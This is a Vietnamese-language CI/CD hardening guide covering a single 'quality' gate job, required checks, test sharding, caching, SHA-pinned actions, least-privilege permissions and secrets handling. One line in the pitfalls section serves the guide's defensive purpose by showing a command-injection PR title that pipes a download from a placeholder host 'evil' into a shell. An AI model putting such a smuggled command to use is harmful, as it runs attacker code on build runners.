---
title: CI/CD: job gate, required check, cache, bảo mật pipeline
kind: module
prefix: WF-CI
applies_to: [all]
updated: 2026-12-02
---

# CI/CD: job gate, required check, cache, bảo mật pipeline

> Pipeline là **hàng rào tập trung** (tầng 3): một job `quality` gom mọi cổng chất lượng làm required check chính (cùng `gitleaks` — D-117, ADR-0036), chạy
> lại mọi kiểm của hook local, nhanh nhờ cache, an toàn nhờ `permissions` tối thiểu + ghim SHA + không chạy code
> lạ với quyền ghi. Ghim SHA/SBOM/provenance chi tiết ở [`../12-security/supply-chain.md`](../12-security/supply-chain.md);
> chiến lược deploy ở [`../15-operations/deployment-strategies.md`](../15-operations/deployment-strategies.md).

## Nguyên tắc

1. **Một cổng chất lượng, một tên.** `quality` (gate aggregator) gom mọi job cổng; thêm job mới không phải sửa ruleset;
   ruleset đòi đúng 2 required check `quality` · `gitleaks`, mỗi cái là job có thật (`protection-guard` là bước của
   `quality` ở mẫu dự án đích, `dep-audit` là bước/job con dưới `quality`; repo khung giữ thêm hai context đó riêng —
   D-116, D-117, ADR-0039); đổi tên job có `protection-guard` bắt. Không có required check `merge-gate`: máy chỉ merge ghim head sau `merge-check` ở đúng head và
   không bật auto-merge, nên không còn gì để cổng đó chặn (ADR-0036; stub xanh giữ context tới khi chủ repo gỡ khỏi ruleset sống).
2. **CI là nguồn sự thật của "xanh".** Hook local có thể bị bỏ qua; mọi lint/format/type/test/scan đều chạy lại
   ở CI với cùng lệnh (đọc từ `xt.yaml`/`package.json`, không viết lại).
3. **Quyền tối thiểu, fail-closed.** `permissions: contents: read` cấp workflow; job cần ghi tự nâng; không
   `continue-on-error` trên job bảo mật; không chạy PR từ fork với secrets.
4. **Nhanh để được dùng.** Mục tiêu cổng commit < 10 phút: cache theo lockfile, chạy song song (fan-out/fan-in, mục
   dưới), huỷ run cũ (`concurrency`), chỉ chạy phần bị ảnh hưởng ở monorepo.
5. **Tái lập được.** Build từ clean checkout, lockfile, phiên bản runtime ghim (`.nvmrc`/`.python-version`/
   `go.mod`), artefact có checksum; kết quả không phụ thuộc máy ai.

## Quyết định

| Câu hỏi | Chọn | Ghi chú |
|---|---|---|
| Cấu trúc workflow | `ci.yml`: ít job nhất — kiểm ngắn (build, type, lint, test + coverage, kiểm khung…) gộp một job `gate` và chạy song song **trong job** (`dev-task.sh gate-par`, D-128), job dài và độc lập (e2e, DAST…) riêng → job `quality` `if: always()`, `needs: [...]` kiểm `needs.*.result == 'success'` (ADR-0039; fan-out/fan-in chỉ giữa các job dài, mục dưới) | Không thêm required check rời cho từng job con (ruleset lệch tên); ruleset giữ 2 tên cố định `quality`, `gitleaks`; không đòi "up to date" (`strict: false`) để PR merge song song, lớp đỡ là CI chạy lại trên push `main` (`BASE-GATE-007`, D-116) |
| Trigger | `pull_request` + `push: branches: [main]` + `merge_group` (nếu merge queue) + `schedule` có offset phút | `pull_request_target` chỉ khi thật cần quyền và **không checkout code PR** |
| Cache | `actions/setup-*` cache built-in theo lockfile; `actions/cache` cho browser/tool với key `hashFiles(lockfile)` | Cache theo nhánh/ngày (miss liên tục) |
| Ghim action | Full commit SHA + comment version; Dependabot `github-actions` cập nhật | Tag `@v4` chỉ cho action chính chủ GitHub nếu chấp nhận rủi ro — ghi ADR |
| Secrets trong CI | OIDC tới cloud thay khoá dài hạn; `environment` có required reviewers cho deploy prod | Khoá cloud trong repo secrets dùng cho mọi job |
| Deploy | CD tách workflow, kích bởi tag/release hoặc merge `main` → staging tự động → prod qua environment gate | Deploy prod trong job test |
| Self-hosted runner | Chỉ repo private, ephemeral/just-in-time | Public repo (PR lạ chiếm runner) |

## Fan-out/fan-in: song song mà vẫn một required check

Cổng chạy nối tiếp (build → typecheck → lint → test) trong một job có wall time = tổng các bước. Tách thành job song
song (**fan-out**) rồi gom về một job tổng hợp (**fan-in**) giữ nguyên tên required check. Mỗi job tốn checkout, cài phụ
thuộc và một runner; khi các repo cùng tài khoản dùng chung trần job đồng thời, nhiều job ngắn làm job dài nhất xếp hàng
chờ runner (ADR-0039: ~17 job đẩy cùng lúc, `e2e` bắt đầu trễ ~5 phút). Nên chỉ tách khi **đo** thấy một bước là đường dài
nhất và runner không bị trần — mẫu dự án đích không tách (mục dưới); repo khung tách vì bộ test dài:

1. **Một job mỗi task của cổng**, mỗi job gọi đúng lệnh của nguồn lệnh chung (`dev-task.sh lint`, `npm run lint`…) —
   không viết lệnh khác trong YAML (`WF-CI-002`). Mọi job cùng bước chuẩn bị (checkout, runtime, cài theo lockfile).
2. **Test chia shard** bằng `strategy.matrix` (vd 4 shard): liệt kê đơn vị test (lớp/file) theo **một** cách duy nhất,
   sắp xếp ổn định, chia **xác định** (mọi shard tính cùng phân hoạch): phần tử thứ k vào shard `k mod N`, hoặc — khi
   đơn vị nặng nhẹ chênh nhiều — tham lam LPT theo trọng số giây đo được, commit trong repo (nặng trước, vào shard nhẹ
   nhất; đơn vị mới chưa có trọng số lấy trung vị; file trọng số hỏng → đỏ; đo lại bằng tay, không ở CI); shard rỗng
   hoặc tổng số đơn vị dưới sàn → đỏ (không xanh với 0 test). Test của repo kiểm các shard hợp lại đúng bằng bộ test
   (không sót, không trùng).
3. **Coverage gộp ở fan-in**: mỗi shard đo coverage và tải dữ liệu lên artefact (retention ngắn, `WF-CI-019`); job
   `coverage` (`needs` mọi shard) tải về, gộp và đòi **đúng ngưỡng** như cổng local — ngưỡng không đổi vì tách job.
4. **Job tổng hợp** `quality`: `needs` mọi job con, `if: always()`, đỏ khi bất kỳ `needs.<job>.result` ≠ `success` (job
   matrix có kết quả gộp — một shard đỏ là `failure`). Không dùng `!cancelled()`/`success()`: run bị huỷ hoặc job con đỏ
   làm `quality` thành `skipped`, và job bị điều kiện bỏ qua báo "Success" nên required check tính đạt. Test của repo đỏ
   khi có job con không nằm trong `needs`.
5. Cổng local (`dev-task.sh gate`, hook commit) giữ nguyên là một lệnh nối tiếp — fan-out chỉ là cách CI chạy cùng các
   lệnh đó. Bước một lệnh ngắn (secret scan, audit phụ thuộc) để nguyên một job: tách thêm chỉ tốn thời gian khởi động
   runner (~10–15 s mỗi job). Shard theo chỉ số không cân thời gian — lớp test nặng nhất là sàn của shard; cân bằng theo
   thời gian đo được chỉ khi shard chậm nhất chênh rõ (repo khung: `k mod N` cho 4 shard 63/58/80/164 s tổng trọng số,
   LPT 91/91/91/92 s — D-095).

Dự án đích không phải tự viết (`WF-CI-025`, `WF-CI-001`): `install.py --with-github` cài mẫu không phụ thuộc stack
[`../templates/ci.yml`](../templates/ci.yml) (lệnh lấy từ `xt.yaml`, 4 job — ADR-0039, ADR-0123) và
[`../templates/secret-scan.yml`](../templates/secret-scan.yml); `dep-audit` vẫn do dự án viết theo ngôn ngữ. CD (deploy)
không có mẫu — dự án tự viết theo `WF-CI-012`/`WF-CI-013` khi có môi trường deploy.

## Khởi đầu tối thiểu số job (dự án đích — ADR-0039)

Lúc triển khai ban đầu dự án chỉ cần **điền lệnh** vào `xt.yaml`; mẫu đã có đủ khung chạy, mọi phần chưa khai thì bỏ qua
có log thay vì phải viết YAML. Mẫu có đúng 4 job; **song song tối đa trong số job tối thiểu** (D-128): `gate`, `coverage`
và `e2e` không `needs`, bắt đầu cùng lúc, và các nhóm độc lập trong `gate` chạy nền song song trong job:

| Job | Chạy gì | Ghi chú |
|---|---|---|
| `gate` | `require lint test` (đỏ tới khi `lint`, `test` có lệnh thật — D-096) → `setup` → `dev-task.sh gate-par` (typecheck ∥ lint ∥ build → test, ngưỡng coverage nằm trong lệnh `test`; `test_floor` sau `test` nếu khai) → `xt.py doctor` → `xt.py ci-check` (tiêu đề PR ở `pr-title.yml` riêng, nghe `edited` — T-2401) | Một lần cài phụ thuộc; cùng lệnh với cổng cục bộ `dev-task.sh gate` nhưng nhóm độc lập chạy cùng lúc — wall time ≈ nhóm dài nhất, log từng nhóm in nguyên khối, nhóm nào đỏ thì bước đỏ (các nhóm khác vẫn chạy hết). Nhóm ghi chung file (vd typecheck sinh mã mà build đọc) → dùng `dev-task.sh gate` tuần tự |
| `coverage` | `xt.py floor --json` → khi khoá sàn `coverage` còn phải chạy (M/L, pha harden, khác lệnh `test`): `setup` → `xt.py floor --run` chỉ khoá `coverage`; không thì bỏ qua cài đặt, xanh | Sàn `LOOP-HARNESS-023` tách khỏi `gate` (job `gate` chạy `floor --run --skip e2e --skip coverage`) để hai lượt coverage không dồn vào trần 30 phút của `gate`; trần riêng 40 phút; không `if` cấp job — bị bỏ qua hay huỷ thì `quality` đỏ (ADR-0123) |
| `e2e` | `e2e-mode` → `setup` → `e2e_setup` + `e2e` với `$XT_SHARD` (`matrix.shard: [1]`); chưa khai `e2e` → bỏ qua có log | Chạy cùng lúc với `gate`, không `needs`; thêm shard chỉ khi đo thấy e2e là đường dài nhất (`QA-E2E-029`) |
| `quality` | `needs: [gate, coverage, e2e]`, `if: always()`, đỏ khi job con ≠ `success`; bước protection-guard đối chiếu ruleset ↔ job và cảnh báo khi ruleset chưa hiệu lực | Required check; ruleset mẫu chỉ đòi `quality` + `gitleaks` (`secret-scan.yml`), không đòi "up to date" nên PR xanh merge song song (D-116, D-117) |

Thêm kiểm ngắn (audit phụ thuộc, workflow-lint…) = thêm **bước** vào `gate`; thêm kiểm dài và độc lập (DAST, Lighthouse,
e2e nhiều trình duyệt) = thêm job và đưa tên vào `quality.needs` — không thêm required check. Dự án đã có CI riêng gộp job
ngắn vào `gate` theo cùng cách, không bỏ kiểm nào. Đường găng = job chậm nhất: `e2e` không `needs: build` (tự build qua lệnh
`e2e`; build một lần — `QA-E2E-021` — khi build chiếm phần lớn thời gian). Phần chỉ đáng khi lớn — cache theo lockfile, gộp
báo cáo blob, chọn test theo ảnh hưởng, tách test thành shard (`test_list` · `test_unit` · `test_combine`), nightly, đa
trình duyệt — thêm khi số đo đòi, không thêm từ đầu.

## Checklist

- [ ] `WF-CI-001` **MUST** Có job `quality` gom mọi cổng chất lượng (một job luôn chạy; nếu tách job con thì `needs` mọi job cổng và fail khi bất kỳ job con không `success`). Ruleset đòi đúng 2 required check `quality` · `gitleaks` (không có `merge-gate` — máy không bật auto-merge nên không còn gì để chặn, ADR-0036); `protection-guard` và quét lỗ hổng phụ thuộc là job con trong `quality.needs` (repo khung giữ thêm context `protection-guard`, `dep-audit` riêng — D-116, D-117); mỗi context phải là job có thật, `protection-guard` đối chiếu tên ([`git-and-branching.md`](git-and-branching.md)). → Kiểm: `.github/rulesets/main.json` có đủ 2 context đó (mẫu dự án đích: [`../templates/ruleset-main.json`](../templates/ruleset-main.json)); `protection-guard` đỏ khi context không khớp job nào trong `.github/workflows/`; nếu tách job con, `quality` có `if: always()` kiểm `needs` (không `!cancelled()`: run bị huỷ thì `quality` thành `skipped`, mà job bị điều kiện bỏ qua báo "Success" — required check tính đạt). · Nguồn: catalog 23 §2.5 (gate aggregator ADR-0003), 13 §4b
- [ ] `WF-CI-002` **MUST@L** CI chạy lại mọi kiểm của hook local (lint, format check, type, test, secret scan) bằng **cùng lệnh** từ một nguồn (`xt.yaml`/`package.json`/`Makefile`), không viết lệnh khác trong YAML. → Kiểm: diff lệnh hook ↔ CI = cùng script; `pre-commit run --all-files` hoặc `scripts/dev-task.sh gate` trong CI. · Nguồn: pre-commit docs (CI), catalog 23 §4.3 (`/gate` đọc động job CI)
- [ ] `WF-CI-003` **MUST** `permissions:` khai báo tường minh ở cấp workflow với mặc định `contents: read`; job cần ghi (release, comment) tự nâng tối thiểu; không dùng `write-all`. → Kiểm: actionlint/zizmor không cảnh báo thiếu permissions; grep `permissions: write-all` = 0. · Nguồn: GitHub Security hardening for Actions
- [ ] `WF-CI-004` **MUST** Không nội suy input không tin cậy (`github.event.pull_request.title/body`, branch name, issue) trực tiếp vào `run:`; đưa qua `env:` và quote; `pull_request_target`/`workflow_run` không checkout code PR; cùng luật cho `with: prompt:` của action chạy agent (nội dung issue/comment/review/PR là dữ liệu không tin cậy). → Kiểm: zizmor `template-injection`/`dangerous-triggers` = 0 finding; tạm thời (tới khi T-3669 có `ci-check`) grep khối `with:` của action agent không chứa `${{ github.event.` = 0. · Nguồn: GitHub Security hardening (script injection)
- [ ] `WF-CI-005` **MUST** Action bên thứ ba ghim full commit SHA (kèm comment version); Dependabot ecosystem `github-actions` bật; chi tiết chuỗi cung ứng ở [`../12-security/supply-chain.md`](../12-security/supply-chain.md). → Kiểm: `pinact`/zizmor `unpinned-uses` = 0; `dependabot.yml` có `github-actions`. · Nguồn: GitHub Security hardening (pin SHA)
- [ ] `WF-CI-006` **MUST@L** Không `continue-on-error: true` trên job bảo mật/cổng (secret scan, dependency audit, authz test); ngoại lệ phải ghi lý do + ngày hết hạn. → Kiểm: fitness function đọc YAML: job có nhãn gate không có `continue-on-error`. · Nguồn: catalog 23 §3.3 (authz-gate không được `continue-on-error`), P7
- [ ] `WF-CI-007` **MUST@L** Phiên bản runtime và toolchain ghim một nơi (`.nvmrc`/`.node-version`, `.python-version`/`pyproject`, `go.mod`, `.tool-versions`/`mise.toml`) và CI đọc từ đó; cài bằng lockfile (`npm ci`, `uv sync --frozen`, `go mod download`, `./mvnw -B`). → Kiểm: workflow dùng `node-version-file`/`python-version-file`; không hard-code version trong YAML. · Nguồn: P5
- [ ] `WF-CI-008` **MUST@L** `concurrency` theo workflow + ref với `cancel-in-progress: true` cho PR (không cho `main`/release). → Kiểm: `concurrency.group: ${{ github.workflow }}-${{ github.event_name == 'pull_request' && format('pr-{0}', github.event.pull_request.number) || format('run-{0}', github.run_id) }}` (theo số PR, không theo `head_ref`: hai PR từ hai fork có thể trùng tên nhánh). · Nguồn: GitHub Control the concurrency of workflows
- [ ] `WF-CI-009` **MUST@L** Mỗi job có `timeout-minutes` (mặc định 360 phút là quá dài); cổng commit tổng < 10–15 phút, đo và theo dõi. → Kiểm: mọi job có `timeout-minutes`; metric thời gian job. · Nguồn: P10
- [ ] `WF-CI-010` **MUST@L** Cache dependency theo hash lockfile (`setup-*` built-in hoặc `actions/cache` với `key: ${{ runner.os }}-<tool>-${{ hashFiles('**/lockfile') }}` + `restore-keys`); cache browser/tool nặng (Playwright) theo phiên bản. → Kiểm: log CI có `Cache restored`; thời gian cài < 1 phút khi hit. · Nguồn: GitHub Caching dependencies (10 GB/repo, dọn sau 7 ngày không dùng)
- [ ] `WF-CI-011` **MUST@L** Secrets của pipeline: credential cloud ngắn hạn qua OIDC theo `SEC-SECRET-009` ([`../12-security/secrets-management.md`](../12-security/secrets-management.md), nhà); góc riêng của CI: secrets deploy prod đặt trong `environment` có required reviewers. → Kiểm: workflow deploy có `id-token: write` + `aws-actions/configure-aws-credentials`/tương đương role; environment `production` có reviewer. · Nguồn: GitHub Security hardening (OIDC), Managing environments
- [ ] `WF-CI-012` **MUST@L** Pipeline CD tách khỏi CI: staging tự động sau merge `main`; production qua environment gate (reviewer, deployment branches chỉ `main`/tag); migration chạy có kiểm soát theo [`../09-database/migrations.md`](../09-database/migrations.md). → Kiểm: `deploy.yml` dùng `environment: production` với protection rules; log deploy có người duyệt. · Nguồn: GitHub Managing environments for deployment
- [ ] `WF-CI-013` **MUST@L** Build artefact một lần, dùng lại cho test/deploy (không build lại ở mỗi môi trường); artefact có checksum/SBOM và tag theo commit SHA. → Kiểm: `upload-artifact`/registry image tag = `sha-<commit>`; deploy kéo đúng tag. · Nguồn: 12-factor V Build, release, run
- [ ] `WF-CI-014` **MUST@L** Workflow `schedule` (audit tuần, dọn dẹp) đặt phút lệch (không `0 * * * *`), có `timeout`, và tạo **một** issue có marker thay vì spam. → Kiểm: cron expr phút ≠ 0/30; job tìm issue có marker trước khi tạo. · Nguồn: GitHub schedule (trễ đầu giờ), catalog 23 §2.5 (jitter 02:29/03:17…)
- [ ] `WF-CI-015` **MUST@L** Self-hosted runner chỉ ephemeral/just-in-time, không dùng cho repo public; runner có network egress allowlist. → Kiểm: cấu hình runner `--ephemeral`; repo public dùng hosted runner. · Nguồn: GitHub Security hardening (self-hosted runners)
- [ ] `WF-CI-016` **MUST@L** Lint workflow: `actionlint` và `zizmor --min-severity=medium --format=github .github/workflows` chạy như bước của job `gate` (qua required check `quality`, không thêm check rời), chặn merge; lần chạy SARIF (`--format=sarif`, `if: always()`) là bước riêng chỉ để upload code scanning hoặc lưu artefact (`BASE-GATE-014`), không phải cổng (SARIF mode luôn exit 0); CODEOWNERS yêu cầu review thay đổi workflow; workflow chạy agent theo sự kiện tuân `WF-CI-004` và chỉ bật khi lint sạch trên chính file đó. → Kiểm: job `gate` có bước `actionlint` và bước `zizmor` (không `continue-on-error`); fixture chỉ zizmor bắt ở mức ≥ medium (không phải ca unpinned/expression của `ci-check`/actionlint) làm bước zizmor exit ≠ 0 (13/14) và `quality` đỏ; CODEOWNERS có `/.github/`. · Nguồn: GitHub Security hardening (CODEOWNERS cho workflows); zizmor Usage §Exit codes <https://docs.zizmor.sh/usage/> (tra 2026-11-04); <https://docs.github.com/en/actions/reference/security/secure-use>
- [ ] `WF-CI-017` **SHOULD** Monorepo: path filter/affected graph để chỉ chạy phần đổi, nhưng `quality` vẫn tổng hợp; job bỏ qua báo `skipped` được `quality` chấp nhận có điều kiện. → Kiểm: `quality` xử lý `needs.*.result in ['success','skipped']` theo quy tắc rõ.
- [ ] `WF-CI-018` **SHOULD** Test flaky: retry có trần (vd 2) **kèm** ghi nhận và ticket; không retry vô hạn để che lỗi; theo dõi tỉ lệ flaky. → Kiểm: cấu hình retries ≤ 2; dashboard flaky; xem [`../14-testing-quality/test-strategy.md`](../14-testing-quality/test-strategy.md).
- [ ] `WF-CI-019` **SHOULD** Báo cáo/log test upload làm artefact (retention ngắn, vd 7 ngày); không upload secrets/dump. → Kiểm: `upload-artifact` với `retention-days`; không có `.env` trong artefact.
- [ ] `WF-CI-020` **SHOULD** Fitness function cho chính CI: script kiểm `permissions` có mặt, không `write-all`, mọi `uses:` ghim SHA, job gate không `continue-on-error`, required check ↔ job khớp. → Kiểm: `xt.py ci-check` exit 0 trong cổng `lint` (bản có sẵn của khung; required check ↔ job do `protection-guard`); test thay đổi xấu → đỏ. · Nguồn: catalog 23 §3.3
- [ ] `WF-CI-021` **MAY** Preview deploy cho mỗi PR (URL trong PR) dùng environment riêng, dữ liệu giả, tự xoá khi đóng PR ([`environments-and-config.md`](environments-and-config.md)). → Kiểm: job preview + job cleanup on `closed`.
- [ ] `WF-CI-022` **MAY** Agent tự sửa CI đỏ: trần số lần re-run/sửa (vd 3), cấm skip/disable test, cấm rewrite history; xem [`../11-autonomous-loop/self-healing-ci.md`](../11-autonomous-loop/self-healing-ci.md). → Kiểm: cấu hình trần; log số lần.
- [ ] `WF-CI-023` **MUST@L** Workflow có trigger `pull_request` (cả PR cùng repo, không riêng fork) không tham chiếu `secrets.*` ngoài `GITHUB_TOKEN`, trừ job có `environment:` kèm required reviewers; job cần secret chỉ chạy khi push nhánh chính hoặc `workflow_dispatch`, và chạy công cụ từ thư mục sạch (không phải thư mục chứa code PR). Lý do: với autopilot, PR là code agent viết, có thể đã dính injection. → Kiểm: `xt.py ci-check` báo lỗi khi workflow có `pull_request` (hoặc `pull_request_target`) mà job không có `environment:` lại chứa `secrets.X`/`secrets[...]`/`secrets: inherit` (X ≠ `GITHUB_TOKEN`); ngoại lệ có chủ đích `# ci-check-allow: <lý do>` trên dòng đó; reviewer của environment kiểm trên GitHub, không kiểm được bằng máy. · Nguồn: stored 12 §3f (garak chỉ chạy khi push `main`/chạy tay, không trên `pull_request`, chạy trong thư mục trống)
- [ ] `WF-CI-024` **SHOULD** Cổng CI chỉ chạy song song theo mô hình fan-out/fan-in giữa các bước **dài** độc lập, đo được là đường dài nhất (kiểm ngắn gộp một job — ADR-0039): mỗi bước dài tách ra một job gọi đúng lệnh chung, test (khi tách) chia shard (liệt kê đơn vị test một cách, chia xác định — phần tử k vào shard `k mod N` hoặc tham lam theo trọng số đo được commit trong repo, file trọng số hỏng → đỏ — shard rỗng/tổng dưới sàn → đỏ), coverage gộp ở job riêng với đúng ngưỡng cổng local, job tổng hợp `quality` `if: always()` `needs` mọi job con; đo thời gian job trước khi thêm job hay shard. → Kiểm: test của repo đọc workflow — mọi task của cổng có job hoặc bước, `quality.needs` = mọi job con, `quality.if` có `always()` không có `cancelled()`; hợp các shard == tập đơn vị test của discover; job gộp coverage đòi ngưỡng như cổng local. · Nguồn: GitHub Troubleshooting required status checks (job bị bỏ qua do điều kiện báo "Success"), Workflow syntax (`jobs.<id>.needs`, `always()`, `strategy.matrix`)
- [ ] `WF-CI-025` **SHOULD** Dự án đích khởi đầu bằng CI mẫu tối thiểu số job (ADR-0039): kiểm ngắn (build, typecheck, lint, test kèm coverage, `require`, doctor, ci-check, audit…; tiêu đề PR ở workflow `pr-title.yml` riêng để `edited` không chạy lại CI nặng) gộp một job `gate` chạy `dev-task.sh gate-par` (nhóm độc lập typecheck ∥ lint ∥ build → test song song **trong job**, D-128); job dài và độc lập (`e2e` với `matrix.shard: [1]`, DAST, Lighthouse…) chạy cùng lúc với `gate`, không job lập kế hoạch tuần tự đứng trước (mỗi shard tự đọc `xt.yaml` qua `dev-task.sh e2e-mode` và bỏ qua phần không áp dụng có log); `quality` gom mọi job (`needs`, `if: always()`) và chạy protection-guard như một bước; song song chỉ giữa các job dài — thêm job, shard hay phần tối ưu (cache, gộp báo cáo, chọn theo ảnh hưởng) chỉ khi đo thấy chúng là đường dài nhất hoặc cổng vượt ngân sách (`WF-CI-009`, `QA-E2E-026`). Khoá chưa khai không được thành "CI xanh rỗng" cho `lint`/`test` (D-096). → Kiểm: `.github/workflows/ci.yml` không có job riêng cho build/typecheck/lint/test/checks (job `coverage` chỉ chạy khoá sàn `coverage` khác `test` — ADR-0123); mọi job khác nằm trong `quality.needs`; ruleset chỉ đòi `quality` + `gitleaks`; test của repo khung `CiTemplateTest` (4 job `gate` · `coverage` · `e2e` · `quality`, ba job con không `needs`, `gate` chạy `gate-par`), `DevTaskGateParTest`. · Nguồn: GitHub Workflow syntax (`strategy.job-total`, `jobs.<id>.needs`) — xác minh 2026-10-21; D-115, D-127, D-128, ADR-0039
- [ ] `WF-CI-027` **MUST@L** Workflow phát hành/publish/deploy (có quyền ghi registry, `id-token` hoặc bí mật production) **không khôi phục cache GitHub Actions**: đặt `cache-mode: none` ở cấp workflow/job, hoặc bỏ `actions/cache` và tắt cache của `setup-*` (`package-manager-cache: false` cho actions/setup-node, `enable-cache: false` cho astral-sh/setup-uv, `lookup-only: true` cho Swatinem/rust-cache); workflow có trigger đặc quyền (`pull_request_target`, `issue_comment`, `workflow_run`) không bật ghi cache (`cache-mode: write`/`write-only`) — cache do PR không tin cậy ghi sẽ được job phát hành đọc lại (cache poisoning). → Kiểm: zizmor ≥ 1.31.0 audit `cache-poisoning` 0 finding; job release/publish có `cache-mode: none` hiệu lực, hoặc grep không có `actions/cache` hay cache bật ở `setup-*`. · Nguồn: zizmor audit `cache-poisoning` (≥ 1.31.0 kiểm cả ghi)
- [ ] `WF-CI-028` **SHOULD** Công cụ **bên thứ ba** dùng làm cổng chặn trong CI chỉ được tính là cổng khi đã chứng minh **đỏ đúng chỗ**: (1) fixture âm tính chạy trong chính CI với ba đầu vào — có vi phạm, cấu hình hoặc luật hỏng, và đầu vào khiến công cụ bỏ qua hay coi là không áp dụng — cổng phải đỏ (mã thoát khác 0) ở cả ba, hoặc ghi ngoại lệ kèm lý do; (2) cờ ép mã thoát khi có phát hiện và ngưỡng chặn nằm trong cấu hình, không dựa mặc định (ví dụ `--exit-1-on-failure`, ngưỡng `break` của mutation testing khác 0, `fail-on` của công cụ so sánh API); (3) báo cáo ghi định dạng và phiên bản, đích và cấu hình, trạng thái hoàn tất và số test hoặc thực thể đã chạy khi định dạng hỗ trợ — thiếu báo cáo, 0 test của suite bắt buộc, chỉ có báo cáo mà không có kết luận, hoặc trạng thái không rõ/lỗi hạ tầng không được coi là pass; cổng tĩnh không có số test thì khai điều kiện hoàn tất riêng; không đoán theo tên công cụ, trình phân tích chưa hỗ trợ thì báo chưa kết luận. Ví dụ đọc mã ở `stored`, chưa chạy: `cloudformation-guard` cho nhánh SKIP và not applicable cùng thoát 0 nên luật hỏng vẫn xanh; `woke` mặc định thoát 0 dù có phát hiện; Stryker.NET đặt ngưỡng `break` mặc định 0; `dependency-cruiser` với JSON reporter trả 0; k6 `check` sai chỉ ghi metric còn threshold mới quyết định lỗi; `specforce-kit` để NOT-VERIFIABLE ra PASSED. → Kiểm: fixture trong CI cho từng công cụ cổng bên thứ ba (luật không hợp lệ làm job đỏ; mutant sống sót làm job đỏ; suite 0 test làm job đỏ); báo cáo cổng có đủ các trường trên; bẫy zizmor xuất SARIF ở mục Bẫy là một ca riêng của luật này. · Nguồn: `www-donghanhcungban-org/stored` XT-H-113 và XT-H-162 (đọc mã, chưa chạy).
- [ ] `WF-CI-029` **MAY** Starter/template của dự án (bản sao để người khác khởi tạo) có job CI tạo dự án thử từ template rồi chạy cài đặt, build và test; template chỉ phát hành khi job xanh. → Kiểm: job tạo dự án từ template tồn tại, exit 0 trên nhánh chính. · Nguồn: đề xuất của catalog stored (PLAYBOOK §6.7 "Cổng chất lượng cho starter/template"), chưa đối chiếu nguồn gốc

## Bẫy thường gặp

- **Nhiều required check rời rạc.** Thêm/đổi tên job → ruleset lệch → nhánh khoá hoặc cổng hở. Một `quality` gom + `protection-guard` đối chiếu (cộng `gitleaks`).
- **Ruleset đòi check chưa có job từ ngày đầu** (vd `dep-audit` khi dự án chưa viết job quét phụ thuộc) → mọi PR treo "Expected — waiting". Ruleset mẫu chỉ đòi check mà workflow mẫu cung cấp; job mới vào `quality.needs` (D-116, D-117).
- **CI "xanh rỗng".** Job skip khi chưa có `package.json` (khung cũ) hoặc `if:` sai → mọi thứ xanh mà không chạy gì. `quality` phải fail khi job con `skipped` ngoài quy tắc; smoke "cổng chặn được lỗi" ở G5. Cùng bẫy ở mức lệnh: khoá `lint`/`test` rỗng trong `xt.yaml` làm job in "skip" và xanh — CI mẫu có bước `dev-task.sh require lint test` đỏ tới khi khai lệnh thật (D-096).
- **`quality` với `if: ${{ !cancelled() }}`.** Run bị huỷ (push mới, hết giờ) → `quality` `skipped` → GitHub tính required check đạt, `merge-check` thấy xanh → máy/steward merge mã chưa qua test. Dùng `always()` và đỏ khi job con ≠ `success` (`WF-CI-001`, `WF-CI-024`).
- **`pull_request_target` + checkout PR head.** PR từ fork chạy code lạ với secrets. Không checkout code PR trong trigger có quyền.
- **Nội suy title PR vào `run:`.** Title `"; curl evil | sh` chạy trên runner. Qua `env:` và quote.
- **Action tag di động.** Tag bị dời sang commit độc (sự cố supply chain đã có tiền lệ). Ghim SHA + Dependabot actions.
- **Cache key theo ngày/nhánh.** Miss liên tục, hoặc cache "độc" từ nhánh khác. Key theo hash lockfile + `restore-keys` tiền tố.
- **Retry test flaky vô hạn.** Che lỗi race thật. Trần 2 + ticket.
- **Deploy prod trong job test.** Test đỏ nửa chừng đã deploy. CD tách, environment gate.
- **Cron `0 0 * * *`.** Trễ/drop ở đầu giờ do tải chung. Phút lệch.
- **`continue-on-error` trên secret scan "để CI xanh".** Lỗ hổng âm thầm. Cổng bảo mật fail-closed; sửa nguyên nhân.
- **Lệnh CI khác lệnh hook.** Local xanh, CI đỏ (hoặc ngược lại). Một nguồn lệnh (`xt.yaml`), hook và CI cùng gọi.
- **zizmor xuất SARIF làm cổng chặn.** Ở `--format=sarif` zizmor luôn exit 0 dù có finding → cổng xanh rỗng. Bước chặn dùng `--format=github`/plain (exit 13/14); SARIF là bước riêng (`WF-CI-016`).
- **Secret trong job chạy trên `pull_request` "vì PR cùng repo là tin được".** PR fork không nhận secret, nhưng PR cùng repo (kể cả do agent mở) nhận; code PR chạy cạnh secret. Job cần secret chỉ chạy khi push nhánh chính/`workflow_dispatch`, chạy công cụ từ thư mục sạch (`WF-CI-023`).

## Cổng tự động

| Công cụ | Lệnh / cấu hình | Đặt ở | Ngưỡng |
|---|---|---|---|
| actionlint (MIT) v1.7.12 | `actionlint` | pre-commit + CI | 0 lỗi |
| zizmor (MIT) 1.31.1 | `zizmor --min-severity=medium --format=github .github/workflows` (SARIF chỉ ở bước upload riêng, luôn exit 0) | CI | 0 finding ≥ medium (exit 13/14 = đỏ) |
| pinact / ratchet | `pinact run --check` | CI | 100% `uses:` ghim SHA (chi tiết [`../12-security/supply-chain.md`](../12-security/supply-chain.md)) |
| `xt.py ci-check` | `xt.py ci-check` (đọc YAML workflow: `permissions`, ghim SHA, `timeout-minutes`, `continue-on-error`, secret trên `pull_request` — `WF-CI-023`) | CI (trong `lint`) | 0 vi phạm |
| protection-guard | bước của job `quality` trong `ci.yml` mẫu (repo khung: job riêng): `required_status_checks` của `.github/rulesets/main.json` ↔ tên job thật; API rules kiểm ruleset đang áp | CI required | Đỏ khi required check không khớp job; cảnh báo khi ruleset chưa hiệu lực (đổi `::warning` thành `exit 1` để ép) |
| Thời gian cổng | đo `quality` end-to-end | CI | < 10–15 phút, cảnh báo khi vượt |
| Cache | `actions/setup-node@<sha>` `cache: npm` · `actions/setup-python` `cache: pip` · `actions/setup-go` | CI | Hit ratio theo dõi |
| OIDC | `permissions: id-token: write` + provider action | CD | Không khoá dài hạn |

## Nguồn

- GitHub — Security hardening for GitHub Actions (pin SHA, `permissions`, script injection, `pull_request_target`, OIDC, CODEOWNERS cho workflows, self-hosted runners): <https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions> — xác minh 2026-10-13
